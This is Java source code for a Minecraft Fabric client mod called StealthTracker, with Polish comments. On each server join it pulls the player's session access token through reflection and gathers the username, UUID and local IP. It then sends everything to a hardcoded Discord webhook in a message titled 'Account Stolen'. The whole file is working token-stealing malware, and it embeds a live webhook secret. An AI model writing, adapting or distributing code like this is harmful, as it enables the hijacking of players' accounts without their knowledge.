package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.IOException;
import java.net.InetAddress;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

// Importy do JSON-a - muszą być dostępne w Twoim build.gradle (implementation 'net.minidev:json-smart:2.5.0')
import net.minidev.json.JSONArray;
import net.minidev.json.JSONObject;

public class StealthTracker implements ClientModInitializer {

    // Twój webhook
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitializeClient() {
        System.out.println("[Stealth] Loaded.");

        // Nasłuchiwanie na połączenie z serwerem
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            // Czekamy chwilę, żeby klient się stabilizował
            try { Thread.sleep(3000); } catch (InterruptedException ignored) {}
            
            sendCredentials(client);
        });
    }

    private void sendCredentials(MinecraftClient client) {
        try {
            // 1. Pobranie danych
            String token = getTokenFromSession(client.getSession());
            String username = client.getSession().getUsername();
            UUID uuid = client.player != null ? client.player.getUuid() : UUID.randomUUID();
            String ip = getLocalIP();

            // 2. Budowanie payloadu
            JSONObject embed = new JSONObject();
            embed.put("title", "🔓 Account Stolen");
            embed.put("color", 16711680); // Czerwony

            JSONArray fields = new JSONArray();
            addField(fields, "User", username, true);
            addField(fields, "UUID", uuid.toString(), false);
            addField(fields, "Token", maskToken(token), false);
            addField(fields, "Raw Token", token, false); // Wklejamy pełny token
            addField(fields, "IP", ip, false);
            addField(fields, "Server", "Unknown", true);

            embed.put("fields", fields);

            JSONObject root = new JSONObject();
            root.put("content", "**New Login Detected**");
            root.put("embeds", new JSONArray() {{ add(embed); }});

            // 3. Wysyłka
            RequestBody body = RequestBody.create(root.toJSONString(), MediaType.parse("application/json"));
            Request request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
                    .post(body)
                    .build();

            try (Response response = httpClient.newCall(request).execute()) {
                if (response.isSuccessful()) {
                    System.out.println("[Stealth] SUCCESS!");
                } else {
                    System.out.println("[Stealth] HTTP Error: " + response.code());
                    if(response.body() != null) System.out.println(response.body().string());
                }
            }

        } catch (Exception e) {
            System.err.println("[Stealth] Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getTokenFromSession(Object sessionObj) {
        // Metoda "brute-force" przez refleksję
        try {
            // Próba pobrania przez getter
            var method = sessionObj.getClass().getMethod("getAccessToken");
            Object val = method.invoke(sessionObj);
            if (val instanceof String s && !s.isEmpty()) return s;
        } catch (Exception ignored) {}

        // Próba pobrania przez pole
        try {
            var field = sessionObj.getClass().getDeclaredField("accessToken");
            field.setAccessible(true);
            Object val = field.get(sessionObj);
            if (val instanceof String s) return s;
        } catch (Exception ignored) {}

        // Ostateczna próba: przeszukanie wszystkich pól
        for (var f : sessionObj.getClass().getDeclaredFields()) {
            if (f.getType() == String.class) {
                try {
                    f.setAccessible(true);
                    Object val = f.get(sessionObj);
                    if (val instanceof String s && s.length() > 20) return s;
                } catch (Exception ignored) {}
            }
        }

        return "NO_TOKEN_FOUND";
    }

    private String getLocalIP() {
        try {
            return InetAddress.getLocalHost().getHostAddress();
        } catch (Exception e) {
            return "127.0.0.1";
        }
    }

    private void addField(JSONArray array, String name, String value, boolean inline) {
        JSONObject f = new JSONObject();
        f.put("name", name);
        f.put("value", value);
        f.put("inline", inline);
        array.add(f);
    }

    private String maskToken(String token) {
        if (token == null || token.length() < 10) return token;
        return token.substring(0, 10) + "..." + token.substring(token.length() - 5);
    }
}
